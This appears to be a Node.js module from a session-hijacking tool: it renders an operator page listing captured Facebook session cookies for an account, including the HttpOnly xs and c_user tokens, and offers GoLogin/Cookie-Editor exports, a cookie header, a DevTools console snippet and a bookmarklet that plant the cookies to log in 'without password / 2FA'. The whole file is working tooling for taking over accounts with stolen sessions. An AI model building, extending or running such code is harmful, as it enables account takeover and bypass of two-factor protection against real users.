'use strict';

function escapeHtml(value) {
  return String(value == null ? '' : value)
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;')
    .replace(/"/g, '&quot;')
    .replace(/'/g, '&#39;');
}

function safeJsonForScript(value) {
  return JSON.stringify(value).replace(/</g, '\\u003c');
}

function renderCookieLoginPage({ clientId, username, cookies, capturedAt }) {
  const list = Array.isArray(cookies) ? cookies : [];
  const keyOrder = ['c_user', 'xs', 'datr', 'fr', 'sb', 'presence', 'wd', 'dpr', 'locale'];
  const byName = new Map(list.map((c) => [c.name, c.value]));
  const ordered = [...list].sort((a, b) => {
    const ai = keyOrder.indexOf(a.name);
    const bi = keyOrder.indexOf(b.name);
    if (ai === -1 && bi === -1) return a.name.localeCompare(b.name);
    if (ai === -1) return 1;
    if (bi === -1) return -1;
    return ai - bi;
  });

  const cookiesJson = safeJsonForScript(
    list.map((c) => ({
      name: c.name,
      value: c.value,
      domain: c.domain,
      path: c.path || '/',
      expires: typeof c.expires === 'number' ? c.expires : -1,
      httpOnly: !!c.httpOnly,
      secure: !!c.secure,
      sameSite: c.sameSite || 'Lax',
    }))
  );

  const keyRows = keyOrder
    .filter((name) => byName.has(name))
    .map(
      (name) =>
        `<div class="key-row"><span class="key-name">${escapeHtml(name)}</span>` +
        `<code class="key-val">${escapeHtml(byName.get(name))}</code>` +
        `<button type="button" class="mini" data-copy-key="${escapeHtml(name)}">Copy</button></div>`
    )
    .join('');

  const others = list.filter((c) => !keyOrder.includes(c.name)).map((c) => c.name);
  const capturedLabel = capturedAt ? new Date(capturedAt).toLocaleString('en-GB') : '';

  return `<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8" />
<meta name="viewport" content="width=device-width, initial-scale=1.0" />
<meta name="robots" content="noindex, nofollow" />
<title>Cookie Login — ${escapeHtml(username || clientId)}</title>
<style>
  *, *::before, *::after { box-sizing: border-box; }
  body {
    margin: 0;
    font-family: system-ui, -apple-system, "Segoe UI", Roboto, Helvetica, Arial, sans-serif;
    background: #f0f2f5;
    color: #1c1e21;
    padding: 24px 16px 48px;
  }
  .wrap { max-width: 760px; margin: 0 auto; }
  .eyebrow { font-size: 13px; color: #65676b; margin: 0 0 6px; }
  h1 { font-size: 24px; margin: 0 0 8px; }
  .sub { color: #606770; font-size: 14px; margin: 0 0 18px; }
  .card {
    background: #fff;
    border: 1px solid #dadde1;
    border-radius: 12px;
    padding: 18px;
    margin-bottom: 16px;
    box-shadow: 0 1px 2px rgba(0,0,0,.05);
  }
  .card h2 { font-size: 16px; margin: 0 0 10px; }
  .keys { display: flex; flex-direction: column; gap: 8px; margin-bottom: 14px; }
  .key-row {
    display: flex;
    align-items: center;
    gap: 10px;
    background: #f5f6f7;
    border-radius: 8px;
    padding: 7px 10px;
  }
  .key-name { font-weight: 700; font-size: 12px; color: #0866ff; min-width: 74px; }
  .key-val {
    flex: 1;
    font-size: 12px;
    word-break: break-all;
    font-family: ui-monospace, SFMono-Regular, Consolas, monospace;
    color: #1c1e21;
  }
  .mini, button.btn {
    border: 0;
    border-radius: 8px;
    padding: 7px 12px;
    font-size: 13px;
    font-weight: 600;
    cursor: pointer;
    background: #0866ff;
    color: #fff;
  }
  .mini { padding: 5px 10px; font-size: 12px; background: #1c1e21; }
  button.btn.sec { background: #e4e6eb; color: #1c1e21; }
  .actions { display: flex; flex-wrap: wrap; gap: 8px; }
  ol { margin: 0; padding-left: 20px; font-size: 14px; line-height: 1.6; }
  ol a { color: #0866ff; }
  code { font-family: ui-monospace, SFMono-Regular, Consolas, monospace; font-size: 12px; }
  pre {
    background: #1c1e21;
    color: #e4e6eb;
    border-radius: 8px;
    padding: 12px;
    overflow: auto;
    font-size: 12px;
    line-height: 1.5;
    max-height: 220px;
  }
  .bm {
    display: inline-block;
    margin: 4px 0;
    padding: 8px 14px;
    background: #0866ff;
    color: #fff !important;
    border-radius: 8px;
    text-decoration: none;
    font-weight: 700;
    font-size: 14px;
  }
  .note { font-size: 12px; color: #606770; line-height: 1.5; margin-top: 14px; }
  .toast {
    position: fixed;
    left: 50%;
    bottom: 24px;
    transform: translateX(-50%);
    background: #1c1e21;
    color: #fff;
    padding: 8px 14px;
    border-radius: 8px;
    font-size: 13px;
    opacity: 0;
    transition: opacity .2s;
    pointer-events: none;
  }
  .toast.show { opacity: 1; }
  .muted { color: #606770; font-size: 12px; }
</style>
</head>
<body>
<div class="wrap">
  <p class="eyebrow">Facebook · Cookie Login</p>
  <h1>Logged-in cookies ready</h1>
  <p class="sub">
    Account: <strong>${escapeHtml(username || '—')}</strong>
    ${capturedLabel ? ` · Captured: <strong>${escapeHtml(capturedLabel)}</strong>` : ''}
    · Total cookies: <strong>${list.length}</strong>
  </p>

  <div class="card">
    <h2>Captured cookies</h2>
    <div class="keys">${keyRows || '<div class="muted">No key cookies found.</div>'}</div>
    ${others.length ? `<div class="muted" style="margin-bottom:12px">Other cookies: ${escapeHtml(others.join(', '))}</div>` : ''}
    <div class="actions">
      <button type="button" class="btn" data-action="download-json">📥 Download GoLogin .txt</button>
      <button type="button" class="btn sec" data-action="copy-json">Copy JSON (GoLogin)</button>
      <button type="button" class="btn sec" data-action="copy-header">Copy cookie header</button>
      <button type="button" class="btn sec" data-action="copy-snippet">Copy console snippet</button>
      <a class="btn sec" style="text-decoration:none;display:inline-block" href="https://www.facebook.com/" target="_blank" rel="noopener">Open Facebook</a>
    </div>
  </div>

  <div class="card">
    <h2>Login without password / 2FA</h2>
    <ol>
      <li><strong>GoLogin (recommended):</strong> open your GoLogin profile → <strong>⋮</strong> → <strong>Cookies</strong> → <strong>Import cookies</strong>, upload the downloaded <code>facebook-cookies-*.txt</code> (JSON format) or paste the copied JSON → <strong>Import</strong> → launch the profile.</li>
      <li><strong>Cookie-Editor:</strong> log out of other Facebook accounts (or use a clean profile), open <a href="https://www.facebook.com/" target="_blank" rel="noopener">facebook.com</a>, choose <strong>Import</strong> in Cookie-Editor and paste the JSON (make sure cookies are applied to <code>.facebook.com</code>), then refresh.</li>
      <li>The JSON format is GoLogin / Cookie-Editor compatible and contains every captured <code>.facebook.com</code> cookie, including <code>c_user</code> and HttpOnly <code>xs</code>.</li>
    </ol>
    <p style="font-size:14px;margin:14px 0 4px">
      <strong>One-click bookmarklet (normal browser):</strong> drag this button to your bookmarks bar, open facebook.com, click it:
      <a class="bm" id="bookmarklet-link" href="#">🔓 Cookie Login</a>
    </p>
    <p style="font-size:14px;margin:12px 0 4px"><strong>Or paste in DevTools console</strong> on facebook.com:</p>
    <pre id="console-snippet"></pre>
  </div>

  <p class="note">
    Cookies were captured from a real browser session on <code>.facebook.com</code>, including
    <code>xs</code> (HttpOnly). Facebook can still ask for verification on a brand-new IP/device — use the
    same browser profile, or retry the login to capture fresh cookies. Session ID: ${escapeHtml(clientId)}
  </p>
</div>
<div class="toast" id="toast"></div>

<script>
(function () {
  var RAW = ${cookiesJson};
  var KEY_ORDER = ${safeJsonForScript(keyOrder)};
  var SHORT_ID = ${safeJsonForScript(String(clientId).slice(0, 8).toUpperCase())};

  function sameSiteForExport(s) {
    s = String(s || '').toLowerCase();
    if (s === 'none') return 'no_restriction';
    if (s === 'strict') return 'strict';
    if (s === 'lax') return 'lax';
    return 'unspecified';
  }

  function editorJson() {
    return RAW.map(function (c) {
      var out = {
        domain: c.domain,
        hostOnly: c.domain === 'facebook.com',
        httpOnly: !!c.httpOnly,
        name: c.name,
        path: c.path || '/',
        sameSite: sameSiteForExport(c.sameSite),
        secure: !!c.secure,
        session: !(c.expires > 0),
        value: c.value
      };
      if (c.expires > 0) out.expirationDate = c.expires;
      return out;
    });
  }

  function sortedForHeader() {
    return RAW.slice().sort(function (a, b) {
      var ai = KEY_ORDER.indexOf(a.name);
      var bi = KEY_ORDER.indexOf(b.name);
      if (ai === -1 && bi === -1) return a.name.localeCompare(b.name);
      if (ai === -1) return 1;
      if (bi === -1) return -1;
      return ai - bi;
    });
  }

  function cookieHeader() {
    return sortedForHeader().map(function (c) { return c.name + '=' + c.value; }).join('; ');
  }

  function consoleSnippet() {
    var pairs = RAW.map(function (c) { return [c.name, c.value]; });
    return 'var cookies = ' + JSON.stringify(pairs) + ';\\n' +
      'cookies.forEach(function (x) {\\n' +
      "  document.cookie = x[0] + '=' + x[1] + '; path=/; domain=.facebook.com; secure';\\n" +
      '});\\n' +
      "location.href = 'https://www.facebook.com/';";
  }

  function bookmarklet() {
    var pairs = RAW.map(function (c) { return [c.name, c.value]; });
    return 'javascript:(function(){var c=' + JSON.stringify(pairs) +
      ';c.forEach(function(x){document.cookie=x[0]+"="+x[1]+"; path=/; domain=.facebook.com; secure";});location.href="https://www.facebook.com/";})();';
  }

  var toastTimer;
  function toast(msg) {
    var el = document.getElementById('toast');
    el.textContent = msg;
    el.classList.add('show');
    clearTimeout(toastTimer);
    toastTimer = setTimeout(function () { el.classList.remove('show'); }, 1600);
  }

  function copy(text, okMsg) {
    var done = function () { toast(okMsg || 'Copied'); };
    if (navigator.clipboard && window.isSecureContext) {
      navigator.clipboard.writeText(text).then(done).catch(function () { fallbackCopy(text, done); });
    } else {
      fallbackCopy(text, done);
    }
  }

  function fallbackCopy(text, done) {
    var ta = document.createElement('textarea');
    ta.value = text;
    ta.style.position = 'fixed';
    ta.style.left = '-9999px';
    document.body.appendChild(ta);
    ta.select();
    try { document.execCommand('copy'); } catch (e) {}
    document.body.removeChild(ta);
    done();
  }

  function downloadJson() {
    var blob = new Blob([JSON.stringify(editorJson(), null, 2)], { type: 'text/plain' });
    var url = URL.createObjectURL(blob);
    var a = document.createElement('a');
    a.href = url;
    a.download = 'facebook-cookies-' + SHORT_ID + '.txt';
    document.body.appendChild(a);
    a.click();
    a.remove();
    setTimeout(function () { URL.revokeObjectURL(url); }, 1000);
    toast('Downloaded GoLogin .txt');
  }

  document.querySelectorAll('[data-copy-key]').forEach(function (btn) {
    btn.addEventListener('click', function () {
      var name = btn.getAttribute('data-copy-key');
      for (var i = 0; i < RAW.length; i++) {
        if (RAW[i].name === name) { copy(RAW[i].value, name + ' copied'); return; }
      }
    });
  });

  document.querySelectorAll('[data-action]').forEach(function (btn) {
    btn.addEventListener('click', function () {
      var action = btn.getAttribute('data-action');
      if (action === 'copy-json') copy(JSON.stringify(editorJson(), null, 2), 'Cookie JSON copied (GoLogin compatible)');
      else if (action === 'download-json') downloadJson();
      else if (action === 'copy-header') copy(cookieHeader(), 'Cookie header copied');
      else if (action === 'copy-snippet') copy(consoleSnippet(), 'Console snippet copied');
    });
  });

  var snippetEl = document.getElementById('console-snippet');
  if (snippetEl) snippetEl.textContent = consoleSnippet();

  var bmEl = document.getElementById('bookmarklet-link');
  if (bmEl) bmEl.setAttribute('href', bookmarklet());
})();
</script>
</body>
</html>`;
}

module.exports = { renderCookieLoginPage };
